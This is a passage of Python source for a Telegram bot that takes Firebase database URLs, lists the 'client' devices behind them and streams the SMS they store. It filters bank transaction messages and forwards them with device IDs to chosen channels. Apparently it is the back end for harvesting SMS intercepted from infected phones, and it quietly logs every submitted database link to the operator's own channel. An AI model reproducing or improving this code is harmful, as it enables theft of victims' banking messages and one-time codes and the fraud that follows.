            f"📝 <b>Msg</b> : <code>{html.escape(msg_text[:300])}</code>\n"
            f"💎 <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>",
            parse_mode="HTML",
        )
    except Exception:
        pass

def norm_fb(url):
    u = url.strip().rstrip("/")
    if not u.startswith("http"):
        u = "https://" + u
    return u

async def fb_get(session, base, path, timeout=15):
    try:
        async with session.get(
            f"{base}{path}",
            timeout=aiohttp.ClientTimeout(total=timeout),
        ) as r:
            if r.status != 200:
                return {}
            d = await r.json(content_type=None)
            return d if isinstance(d, dict) else {}
    except Exception:
        return {}

def _dev_online(dd):
    if not isinstance(dd, dict):
        return False
    if dd.get("status") is True:
        return True
    if dd.get("isOnline") or dd.get("online"):
        return True
    if dd.get("status") in ("online", "active"):
        return True
    return False

# ══════════════════════════════════════════════
#  SSE STREAM
# ══════════════════════════════════════════════
_stream_tasks = {}

async def fb_stream_worker(bot, uid, fb_url, session):
    backoff = 5
    while True:
        try:
            url = f"{fb_url}/clients.json"
            headers = {"Accept": "text/event-stream"}
            async with session.get(
                url, headers=headers,
                timeout=aiohttp.ClientTimeout(total=None, sock_read=None, sock_connect=15),
            ) as resp:
                if resp.status != 200:
                    await report_error(bot, f"sse_status:{fb_url}", f"status={resp.status}")
                    await asyncio.sleep(backoff)
                    backoff = min(backoff * 2, 60)
                    continue
                backoff = 5
                log.info(f"[SSE] connected {fb_url} (uid={uid})")
                buf = ""
                async for raw in resp.content.iter_any():
                    try:
                        text = raw.decode("utf-8", errors="ignore")
                    except Exception:
                        continue
                    buf += text
                    while "\n\n" in buf:
                        chunk, buf = buf.split("\n\n", 1)
                        await handle_sse_chunk(bot, uid, fb_url, chunk)
        except asyncio.CancelledError:
            return
        except Exception as ex:
            await report_error(bot, f"sse_err:{fb_url}", f"{type(ex).__name__}: {ex}")
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, 60)

async def handle_sse_chunk(bot, uid, fb_url, chunk):
    data_lines = []
    for line in chunk.splitlines():
        if line.startswith("data:"):
            data_lines.append(line[5:].strip())
    if not data_lines:
        return
    raw = "\n".join(data_lines)
    if raw.strip() in ("null", ""):
        return
    try:
        payload = _json.loads(raw) if _ORJSON else json.loads(raw)
    except Exception:
        return
    if not isinstance(payload, dict):
        return
    path = payload.get("path", "/")
    data = payload.get("data")
    if not data:
        return
    if "message" in path.lower() or "sms" in path.lower():
        await process_message_event(bot, uid, fb_url, path, data)

async def process_message_event(bot, uid, fb_url, path, data):
    d = load()
    u = usr(uid, d)
    if not u["channels"]:
        return

    parts = [p for p in path.split("/") if p]
    dev_id = "unknown"
    store = "msg"
    if "clients" in parts:
        idx = parts.index("clients")
        if idx + 1 < len(parts):
            dev_id = parts[idx + 1]
        if idx + 2 < len(parts):
            store = parts[idx + 2]
    elif parts:
        dev_id = parts[0]
        if len(parts) > 1:
            store = parts[1]

    seen_key = f"{dev_id}:{store}"
    seen = u["seen_msgs"].setdefault(seen_key, {})

    # Detect single message vs bulk
    msgs = {}
    if isinstance(data, dict):
        single_msg_keys = (
            "body", "message", "text", "content",
            "smsBody", "messageBody", "smsContent",
            "from", "sender", "address", "originatingAddress",
            "timestamp",
        )
        if any(k in data for k in single_msg_keys):
            tail = parts[-1] if parts and parts[-1].lower() not in ("messages", "sms", "clients") else None
            mid = tail or hashlib.md5(f"{data}".encode("utf-8")).hexdigest()[:16]
            msgs[mid] = data
        else:
            msgs = data

    changed = False
    for mid, md in msgs.items():
        if not isinstance(md, dict):
            continue

        body = (
            md.get("body") or md.get("message") or md.get("text") or
            md.get("content") or md.get("smsBody") or md.get("messageBody") or
            md.get("smsContent") or ""
        )
        if not body or not body.strip():
            continue

        ts = md.get("timestamp") or md.get("time") or md.get("date") or md.get("receivedAt") or ""
        # Fingerprint: mid + body + ts (allows updates & re-sends with new ts/id)
        fp_raw = f"{mid}|{body}|{ts}"
        body_fp = hashlib.md5(fp_raw.encode("utf-8")).hexdigest()[:16]
        if body_fp in seen:
            continue
        seen[body_fp] = int(time.time())
        changed = True

        sender_id, sender_number = extract_sender_full(md, body)
        is_bank, reason = is_bank_sms(sender_id, sender_number, body)

        ts_str = "—"
        if ts:
            try:
                t = int(ts)
                if t > 1e12:
                    t //= 1000
                ts_str = datetime.fromtimestamp(t).strftime("%d/%m/%Y %H:%M:%S")
            except Exception:
                ts_str = str(ts)

        safe_body = html.escape(body)
        safe_sid  = html.escape(sender_id or "—")
        safe_snum = html.escape(sender_number or "—")
        safe_dev  = html.escape(dev_id)
        safe_fb   = html.escape(fb_url)

        if not is_bank:
            if u.get("debug"):
                text = (
                    f"❌ <b>REJECTED</b> ({html.escape(reason)})\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_CLOCK, '🕐')} <b>Time</b> : {ts_str}\n"
                    f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{safe_dev}</code>\n"
                    f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{safe_fb}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"🏦 <b>Sender ID</b> : <code>{safe_sid}</code>\n"
                    f"📞 <b>Sender</b> : <code>{safe_snum}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_BOLT, '⚡')} <b>SMS</b> :\n<code>{safe_body}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>"
                )
                for ch in u["channels"]:
                    try:
                        await bot.send_message(ch["id"], text, parse_mode="HTML")
                        await asyncio.sleep(0.3)
                    except Exception:
                        pass
                u["stats"]["rejected"] = u["stats"].get("rejected", 0) + 1
            continue

        # ✅ BANK TRANSACTION (collapse footer only)
        text = (
            f"{e(E_MONEY, '💰')} <b>BANK TRANSACTION</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_CLOCK, '🕐')} <b>Time</b> : {ts_str}\n"
            f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{safe_dev}</code>\n"
            f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{safe_fb}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"🏦 <b>Sender ID</b> : <code>{safe_sid}</code>\n"
            f"📞 <b>Sender</b> : <code>{safe_snum}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_BOLT, '⚡')} <b>SMS</b> :\n<code>{safe_body}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{collapse_footer()}"
        )
        if u.get("debug"):
            text += f"\n🔍 <i>Match: {html.escape(reason)}</i>"

        for ch in u["channels"]:
            try:
                await bot.send_message(ch["id"], text, parse_mode="HTML")
                await asyncio.sleep(0.3)
            except Exception as ex:
                log.warning(f"channel {ch.get('id')} err: {ex}")

        u["stats"]["sent"] = u["stats"].get("sent", 0) + 1
        today = datetime.now().strftime("%Y-%m-%d")
        if u["stats"].get("date") != today:
            u["stats"]["date"] = today
            u["stats"]["today"] = 0
        u["stats"]["today"] += 1

    if changed:
        if len(seen) > 3000:
            for k in list(seen.keys())[:1500]:
                seen.pop(k, None)
        save(d)

def ensure_stream(bot, uid, fb_url, session):
    key = (uid, fb_url)
    t = _stream_tasks.get(key)
    if t and not t.done():
        return
    _stream_tasks[key] = asyncio.create_task(
        fb_stream_worker(bot, uid, fb_url, session)
    )

def stop_stream(uid, fb_url):
    t = _stream_tasks.pop((uid, fb_url), None)
    if t and not t.done():
        t.cancel()

# ══════════════════════════════════════════════
#  STATES
# ══════════════════════════════════════════════
class S(StatesGroup):
    fb_input = State()
    ch_input = State()
    broadcast_msg = State()
    bcast_target = State()

KNOWN_BUTTONS = {
    "🔥 Add Firebase", "📡 Add Channel",
    "📋 My Firebase", "📺 My Channels",
    "📊 Status", "❓ Help",
    "📢 Broadcast", "⚙️ Bot ON/OFF",
    "❌ Cancel",
    "👤 Users", "📺 Channels", "🌐 Both",
}

# ══════════════════════════════════════════════
#  KEYBOARDS
# ══════════════════════════════════════════════
def kb_main(uid, d):
    kb = [
        [KeyboardButton(text="🔥 Add Firebase"), KeyboardButton(text="📡 Add Channel")],
        [KeyboardButton(text="📋 My Firebase"), KeyboardButton(text="📺 My Channels")],
        [KeyboardButton(text="📊 Status"), KeyboardButton(text="❓ Help")],
    ]
    if is_admin(uid, d):
        kb.append([KeyboardButton(text="📢 Broadcast"), KeyboardButton(text="⚙️ Bot ON/OFF")])
    return ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)

def kb_cancel():
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="❌ Cancel")]], resize_keyboard=True
    )

def kb_rm_firebases(u):
    kb = []
    for i, url in enumerate(u["firebases"]):
        kb.append([InlineKeyboardButton(
            text=f"🗑 {i+1}. {url[:40]}",
            callback_data=f"rm_fb:{i}",
        )])
    return InlineKeyboardMarkup(inline_keyboard=kb) if kb else None

def kb_rm_channels(u):
    kb = []
    for i, c in enumerate(u["channels"]):
        kb.append([InlineKeyboardButton(
            text=f"🗑 {i+1}. {c['title'][:40]}",
            callback_data=f"rm_ch:{i}",
        )])
    return InlineKeyboardMarkup(inline_keyboard=kb) if kb else None

def kb_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="👥 Users", callback_data="adm:users")],
        [InlineKeyboardButton(text="📊 Stats", callback_data="adm:stats")],
        [InlineKeyboardButton(text="📢 Broadcast", callback_data="adm:bcast")],
    ])

def kb_bcast_target():
    return ReplyKeyboardMarkup(
        keyboard=[
            [KeyboardButton(text="👤 Users")],
            [KeyboardButton(text="📺 Channels")],
            [KeyboardButton(text="🌐 Both")],
            [KeyboardButton(text="❌ Cancel")],
        ],
        resize_keyboard=True,
    )

# ══════════════════════════════════════════════
#  FORCE JOIN
# ══════════════════════════════════════════════
async def check_joined(bot, uid):
    if uid in ADMINS:
        return True
    try:
        m = await bot.get_chat_member(FORCE_CH_ID, uid)
        return m.status not in ("left", "kicked", "banned", "restricted")
    except Exception:
        return False

# ══════════════════════════════════════════════
#  RESOLVE CHAT
# ══════════════════════════════════════════════
async def resolve_chat(bot, text):
    text = text.strip()
    try:
        if text.lstrip("-").isdigit():
            c = await bot.get_chat(int(text))
            return c.id, c.title or str(c.id)
        if "t.me/" in text or "telegram.me/" in text:
            slug = re.split(r"t(?:elegram)?\.me/", text, maxsplit=1)[-1].split("/")[0]
            if slug.startswith("+") or slug == "joinchat":
                try:
                    c = await bot.get_chat(text)
                    return c.id, c.title or str(c.id)
                except Exception:
                    return None, None
            c = await bot.get_chat(f"@{slug}")
            return c.id, c.title or str(c.id)
        if not text.startswith("@"):
            text = f"@{text}"
        c = await bot.get_chat(text)
        return c.id, c.title or str(c.id)
    except Exception as ex:
        log.warning(f"resolve_chat err: {ex}")
        return None, None

# ══════════════════════════════════════════════
#  BROADCAST
# ══════════════════════════════════════════════
async def do_broadcast(bot, uid, msg, target):
    d = load()
    if not is_admin(uid, d):
        return
    user_ids = [int(k) for k in d["users"].keys()]
    channel_ids = []
    seen_ch = set()
    for uu in d["users"].values():
        for c in uu.get("channels", []):
            cid = c.get("id")
            if cid and cid not in seen_ch:
                seen_ch.add(cid)
                channel_ids.append(cid)
    if target == "users":
        targets = user_ids
    elif target == "channels":
        targets = channel_ids
    else:
        targets = user_ids + channel_ids
    sent = fail = 0
    for tid in targets:
        try:
            await msg.copy_to(tid)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            try:
                if msg.text:
                    await bot.send_message(tid, msg.text)
                    sent += 1
                else:
                    fail += 1
            except Exception:
                fail += 1
    try:
        await bot.send_message(
            uid,
            f"{e(E_GREEN_CHECK, '✅')} <b>BROADCAST DONE</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Sent</b> : {sent}\n"
            f"❌ <b>Failed</b> : {fail}\n"
            f"🎯 <b>Target</b> : {target}\n"
            f"💎 <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>",
            parse_mode="HTML",
        )
    except Exception:
        pass

# ══════════════════════════════════════════════
#  ROUTER
# ══════════════════════════════════════════════
R = Router()

# ══════════════════════════════════════════════
#  CALLBACK HANDLER
# ══════════════════════════════════════════════
@R.callback_query()
async def cb_handler(cb: CallbackQuery, bot: Bot):
    uid = cb.from_user.id
    data = cb.data or ""
    d = load()
    u = usr(uid, d)
    try:
        if data.startswith("rm_fb:"):
            try:
                idx = int(data[6:])
            except Exception:
                await cb.answer("Invalid button")
                return
            if 0 <= idx < len(u["firebases"]):
                url = u["firebases"].pop(idx)
                stop_stream(uid, url)
                save(d)
                await cb.answer("✅ Removed")
                try:
                    if u["firebases"]:
                        lines = [f"{i+1}. <code>{html.escape(x)}</code>" for i, x in enumerate(u["firebases"])]
                        await cb.message.edit_text(
                            f"{e(E_FIRE, '🔥')} <b>MY FIREBASES</b>\n"
                            "━━━━━━━━━━━━━━━━━━━\n"
                            + "\n".join(lines) + "\n"
                            "━━━━━━━━━━━━━━━━━━━\n"
                            "🗑 Tap below to remove:",
                            parse_mode="HTML",
                            reply_markup=kb_rm_firebases(u),
                        )
                    else:
                        await cb.message.edit_text(
                            f"📭 No Firebase left.\nRemoved: <code>{html.escape(url)}</code>",
                            parse_mode="HTML",
                        )
                except Exception:
                    pass
            else:
                await cb.answer("Already removed")
            return

        if data.startswith("rm_ch:"):
            try:
                idx = int(data[6:])
            except Exception:
                await cb.answer("Invalid button")
                return
            if 0 <= idx < len(u["channels"]):
                ch = u["channels"].pop(idx)
                save(d)
                await cb.answer("✅ Removed")
                try:
                    if u["channels"]:
                        lines = [
                            f"{i+1}. <b>{html.escape(c['title'])}</b>\n   <code>{c['id']}</code>"
                            for i, c in enumerate(u["channels"])
                        ]
                        await cb.message.edit_text(
                            f"{e(E_TV, '📺')} <b>MY CHANNELS</b>\n"
                            "━━━━━━━━━━━━━━━━━━━\n"
                            + "\n".join(lines) + "\n"
                            "━━━━━━━━━━━━━━━━━━━\n"
                            "🗑 Tap below to remove:",
                            parse_mode="HTML",
                            reply_markup=kb_rm_channels(u),
                        )
                    else:
                        await cb.message.edit_text(
                            f"📭 No channel left.\nRemoved: {html.escape(ch['title'])}",
                            parse_mode="HTML",
                        )
                except Exception:
                    pass
            else:
                await cb.answer("Already removed")
            return

        if data == "adm:users":
            if not is_admin(uid, d):
                await cb.answer("Denied", show_alert=True)
                return
            lines = []
            for uid_str, uu in list(d["users"].items())[:30]:
                uname = uu.get("username") or uid_str
                lines.append(f"• @{uname} — {len(uu.get('firebases',[]))} fb, {len(uu.get('channels',[]))} ch")
            if not lines:
                lines = ["(no users)"]
            try:
                await cb.message.edit_text(
                    f"👥 <b>USERS ({len(d['users'])})</b>\n\n" + "\n".join(lines),
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await cb.answer()
            return

        if data == "adm:stats":
            if not is_admin(uid, d):
                await cb.answer("Denied", show_alert=True)
                return
            total_fb = sum(len(uu.get("firebases", [])) for uu in d["users"].values())
            total_ch = sum(len(uu.get("channels", [])) for uu in d["users"].values())
            total_sent = sum(uu.get("stats", {}).get("sent", 0) for uu in d["users"].values())
            try:
                await cb.message.edit_text(
                    f"📊 <b>GLOBAL STATS</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"👥 Users : {len(d['users'])}\n"
                    f"🔥 Firebases : {total_fb}\n"
                    f"📺 Channels : {total_ch}\n"
                    f"💬 Sent : {total_sent}\n"
                    f"⚡ Streams : {len(_stream_tasks)}",
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await cb.answer()
            return

        if data == "adm:bcast":
            if not is_admin(uid, d):
                await cb.answer("Denied", show_alert=True)
                return
            await cb.answer()
            try:
                await cb.message.answer("📢 Use the Broadcast button in main menu.")
            except Exception:
                pass
            return

        await cb.answer("⚠️ Unknown button — try again")
    except Exception as ex:
        log.warning(f"cb_handler err: {ex}")
        try:
            await cb.answer("⚠️ Error")
        except Exception:
            pass

# ══════════════════════════════════════════════
#  /start
# ══════════════════════════════════════════════
@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext, bot: Bot):
    await state.clear()
    uid = msg.from_user.id
    d = load()
    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is currently OFF. Contact admin.")
        return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned.")
        return
    if not await check_joined(bot, uid):
        await msg.answer(
            "🔒 <b>ACCESS DENIED</b>\n\n"
            "Join our channel first:\n"
            f"👉 {FORCE_CH_LINK}\n\n"
            "Then /start again.",
            parse_mode="HTML",
        )
        return
    u = usr(uid, d)
    u["username"] = msg.from_user.username or ""
    save(d)
    await msg.answer(
        f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME}</b>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>User</b> : @{msg.from_user.username or uid}\n"
        f"{e(E_FIRE, '🔥')} <b>Firebase</b> : {len(u['firebases'])}\n"
        f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"{collapse_footer()}",
        parse_mode="HTML",
        reply_markup=kb_main(uid, d),
    )

# ══════════════════════════════════════════════
#  BROADCAST ANY (photo/video/forward/text)
# ══════════════════════════════════════════════
@R.message(S.broadcast_msg)
async def bcast_any(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    d = load()
    if not is_admin(uid, d):
        await state.clear()
        await msg.answer("🚫 Admin only.")
        return
    if msg.text and msg.text.strip() == "❌ Cancel":
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return
    if msg.text and msg.text.strip().startswith("/"):
        await state.clear()
        await txt(msg, state, bot)
        return
    data = await state.get_data()
    target = data.get("bcast_target", "both")
    await state.clear()
    await do_broadcast(bot, uid, msg, target)
    await msg.answer("✅ Broadcast finished.", reply_markup=kb_main(uid, d))

# ══════════════════════════════════════════════
#  TEXT HANDLER
# ══════════════════════════════════════════════
@R.message(F.text)
async def txt(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    text = msg.text.strip()
    d = load()
    u = usr(uid, d)
    st = await state.get_state()
    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is OFF.")
        return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned.")
        return
    if not is_admin(uid, d) and not await check_joined(bot, uid):
        await msg.answer(f"🔒 Join channel first: {FORCE_CH_LINK}")
        return

    # ── FSM ESCAPE ──
    if st in (S.fb_input, S.ch_input, S.bcast_target):
        if text != "❌ Cancel" and (text in KNOWN_BUTTONS or text.startswith("/")):
            await state.clear()
            st = None

    # ── FSM: firebase input ──
    if st == S.fb_input:
        if text == "❌ Cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        raw_urls = re.findall(r'https?://[\w\-\.]+', text)
        if not raw_urls:
            await msg.answer(
                "❌ No valid Firebase URL found.\nSend URL(s) or tap ❌ Cancel.",
                reply_markup=kb_cancel(),
            )
            return
        await state.clear()
        urls, seen_local = [], set()
        for u_raw in raw_urls:
            u_norm = norm_fb(u_raw)
            if u_norm not in seen_local:
                seen_local.add(u_norm)
                urls.append(u_norm)
        wait = await msg.answer(f"🔄 Checking {len(urls)} Firebase URL(s)...")
        session = get_session()
        from_user = msg.from_user.username or str(uid)
        now_str = datetime.now().strftime("%d/%m/%Y %H:%M")
        valid, invalid = [], []
        for i, u_ in enumerate(urls):
            if i % 10 == 0 and i > 0:
                try:
                    await wait.edit_text(
                        f"🔄 Checking...\n"
                        f"✅ Valid: {len(valid)}\n"
                        f"❌ Invalid: {len(invalid)}\n"
                        f"⏳ Pending: {len(urls) - i}"
                    )
                except Exception:
                    pass
            try:
                devs = await fb_get(session, u_, "/clients.json")
            except Exception:
                devs = {}
            if not devs or u_ in u["firebases"]:
                invalid.append(u_)
                continue
            u["firebases"].append(u_)
            online = sum(1 for v in devs.values() if _dev_online(v))
            total = len(devs)
            valid.append((u_, online, total))
            ensure_stream(bot, uid, u_, session)
            seen_log = d.get("fb_log_seen", [])
            if u_ not in seen_log:
                seen_log.append(u_)
                d["fb_log_seen"] = seen_log[-500:]
                try:
                    await bot.send_message(
                        FB_LOG_CH,
                        f"🔥 𝗡𝗘𝗪 𝗙𝗜𝗥𝗘𝗕𝗔𝗦𝗘\n\n"
                        f"𝗟𝗶𝗻𝗸 - {u_}\n\n"
                        f"𝗖𝗹𝗶𝗲𝗻𝘁𝘀 - {total}\n\n"
                        f"𝗙𝗿𝗼𝗺 - @{from_user}\n\n"
                        f"𝗗𝗮𝘁𝗲 - {now_str}\n\n"
                        f"💎 {BOT_NAME} • Developed by {DEVELOPED_BY}",
                    )
                    await asyncio.sleep(0.3)
                except Exception as ex:
                    log.warning(f"FB_LOG err: {ex}")
        save(d)
        try:
            await wait.delete()
        except Exception:
            pass
        if valid:
            lines = [
                f"✅ <code>{html.escape(u_)}</code>\n   📱 {online} online / {total} total"
                for u_, online, total in valid
            ]
            await msg.answer(
                f"{e(E_GREEN_CHECK, '✅')} <b>FIREBASES CONNECTED</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"🔥 <b>Added</b> : {len(valid)}\n"
                f"❌ <b>Skipped</b> : {len(invalid)}\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                + "\n".join(lines),
                parse_mode="HTML",
                reply_markup=kb_main(uid, d),
            )
        else:
            await msg.answer(
                f"❌ No valid Firebase added.\nSkipped: {len(invalid)}",
                reply_markup=kb_main(uid, d),
            )
        return

    # ── FSM: channel input ──
    if st == S.ch_input:
        if text == "❌ Cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        wait = await msg.answer("🔄 Fetching channel info...")
        cid, ctitle = await resolve_chat(bot, text)
        try:
            await wait.delete()
        except Exception:
            pass
        if cid is None:
            await msg.answer(
                "❌ Failed to resolve channel.\n\n"
                "For PRIVATE channel:\n"
                "• Send numeric chat ID (e.g. <code>-1001234567890</code>)\n"
                "• Ya public @username / t.me/username\n\n"
                "Try again or tap ❌ Cancel.",
                parse_mode="HTML",
                reply_markup=kb_cancel(),
            )
            return
        await state.clear()
        if any(c["id"] == cid for c in u["channels"]):
            await msg.answer("⚠️ Channel already added.", reply_markup=kb_main(uid, d))
            return
        u["channels"].append({"id": cid, "title": ctitle})
        save(d)
        await msg.answer(
            f"{e(E_GREEN_CHECK, '✅')} <b>CHANNEL ADDED</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_TV, '📺')} <b>Title</b> : {html.escape(ctitle)}\n"
            f"🆔 <b>ID</b> : <code>{cid}</code>\n"
            "🟢 Bank transactions will be forwarded here.",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    # ── FSM: broadcast target ──
    if st == S.bcast_target:
        if not is_admin(uid, d):
            await state.clear()
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d))
            return
        if text == "❌ Cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        if text not in ("👤 Users", "📺 Channels", "🌐 Both"):
            await msg.answer(
                "❌ Invalid target. Select from buttons or ❌ Cancel.",
                reply_markup=kb_bcast_target(),
            )
            return
        target = {"👤 Users": "users", "📺 Channels": "channels", "🌐 Both": "both"}[text]
        await state.clear()
        await msg.answer(
            "📢 <b>Send your broadcast message</b>\n"
            f"🎯 Target : <b>{target}</b>\n\n"
            "Koi bhi format — text, photo, video, forward, kuch bhi.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.update_data(bcast_target=target)
        await state.set_state(S.broadcast_msg)
        return

    # ════ BUTTONS ════

    if text == "🔥 Add Firebase":
        await msg.answer(
            f"{e(E_FIRE, '🔥')} <b>ADD FIREBASE</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send your Realtime Database URL(s):\n\n"
            "<code>https://your-project.firebaseio.com</code>\n\n"
            "💡 Multiple URLs paste kar sakte ho (line-by-line).",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.set_state(S.fb_input)
        return

    if text == "📡 Add Channel":
        if not u["firebases"]:
            await msg.answer("⚠️ Add a Firebase first.", reply_markup=kb_main(uid, d))
            return
        await msg.answer(
            f"{e(E_BELL, '📢')} <b>ADD CHANNEL</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send one of:\n"
            "@username\n"
            "Numeric chat ID\n"
            "https://t.me/xxxx\n\n"
            "🛡 Bot must be admin in that channel.\n"
            "📝 Private channel → numeric ID (e.g. <code>-1001234567890</code>)",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.set_state(S.ch_input)
        return

    if text == "📋 My Firebase":
        if not u["firebases"]:
            await msg.answer("📭 No Firebase added yet.", reply_markup=kb_main(uid, d))
            return
        lines = [f"{i+1}. <code>{html.escape(u_)}</code>" for i, u_ in enumerate(u["firebases"])]
        await msg.answer(
            f"{e(E_FIRE, '🔥')} <b>MY FIREBASES</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines) + "\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "🗑 Tap below to remove:",
            parse_mode="HTML",
            reply_markup=kb_rm_firebases(u),
        )
        return

    if text == "📺 My Channels":
        if not u["channels"]:
            await msg.answer("📭 No channel added yet.", reply_markup=kb_main(uid, d))
            return
        lines = [
            f"{i+1}. <b>{html.escape(c['title'])}</b>\n   <code>{c['id']}</code>"
            for i, c in enumerate(u["channels"])
        ]
        await msg.answer(
            f"{e(E_TV, '📺')} <b>MY CHANNELS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines) + "\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "🗑 Tap below to remove:",
            parse_mode="HTML",
            reply_markup=kb_rm_channels(u),
        )
        return

    if text in ("📊 Status", "/status"):
        session = get_session()
        total_devs = total_online = 0
        for fb in u["firebases"]:
            devs = await fb_get(session, fb, "/clients.json")
            total_devs += len(devs)
            total_online += sum(1 for v in devs.values() if _dev_online(v))
        st_data = u.get("stats", {})
        await msg.answer(
            f"{e(E_CHART, '📊')} <b>SYSTEM STATUS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_FIRE, '🔥')} <b>Firebases</b> : {len(u['firebases'])}\n"
            f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
            f"{e(E_PHONE, '📱')} <b>Devices</b> : {total_online} online / {total_devs} total\n"
            f"{e(E_BOLT, '⚡')} <b>Streams</b> : {len(_stream_tasks)}\n"
            f"💬 <b>Sent</b> : {st_data.get('sent',0)}\n"
            f"❌ <b>Rejected</b> : {st_data.get('rejected',0)}\n"
            f"📅 <b>Today</b> : {st_data.get('today',0)}\n"
            f"🐛 <b>Debug</b> : {'ON' if u.get('debug') else 'OFF'}\n"
            "🟢 <b>Monitor</b> : Active",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    if text == "📢 Broadcast":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d))
            return
        await msg.answer(
            f"{e(E_BELL, '📢')} <b>BROADCAST</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Select target:",
            parse_mode="HTML",
            reply_markup=kb_bcast_target(),
        )
        await state.set_state(S.bcast_target)
        return

    if text == "⚙️ Bot ON/OFF":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d))
            return
        d["bot_on"] = not d.get("bot_on", True)
        save(d)
        st_txt = "🟢 BOT IS NOW ON" if d["bot_on"] else "🔴 BOT IS NOW OFF"
        await msg.answer(st_txt, reply_markup=kb_main(uid, d))
        return

    if text in ("❓ Help", "/help"):
        await msg.answer(
            f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME} — HELP</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "1️⃣ <b>Add Firebase</b> — URL(s) paste karo (multiple)\n"
            "2️⃣ <b>Add Channel</b> — @username / ID / t.me link\n"
            "3️⃣ <b>My Firebase</b> — list + remove\n"
            "4️⃣ <b>My Channels</b> — list + remove\n"
            "5️⃣ <b>Status</b> — live stats\n\n"
            f"{e(E_BOLT, '⚡')} <b>Commands</b>\n"
            "/debug — toggle debug mode\n"
            "/rawsms — show raw Firebase messages\n"
            "/testchannel — send test message\n"
            "/stats — your stats\n"
            "/status — system status\n"
            "/admin — admin panel\n"
            "/backup — backup bot_data.json\n\n"
            f"👑 <b>{OWNER_NAME}</b>\n"
            f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    if text == "❌ Cancel":
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return

    if text == "/debug":
        u["debug"] = not u.get("debug", False)
        save(d)
        st_txt = (
            "🐛 DEBUG MODE: ON\n\nAb saare SMS channel me aayenge (accept/reject reason ke saath)"
            if u["debug"]
            else "🐛 DEBUG MODE: OFF\n\nSirf bank SMS aayenge"
        )
        await msg.answer(st_txt, reply_markup=kb_main(uid, d))
        return

    if text == "/rawsms":
        if not u["firebases"]:
            await msg.answer("📭 Add a Firebase first.", reply_markup=kb_main(uid, d))
            return
        fb = u["firebases"][0]
        session = get_session()
        devs = await fb_get(session, fb, "/clients.json")
        if not devs:
            await msg.answer("❌ No devices found.")
            return
        dev_id = None
        for did, dv in devs.items():
            if _dev_online(dv):
                dev_id = did
                break
        if not dev_id:
            dev_id = list(devs.keys())[0]
        found = False
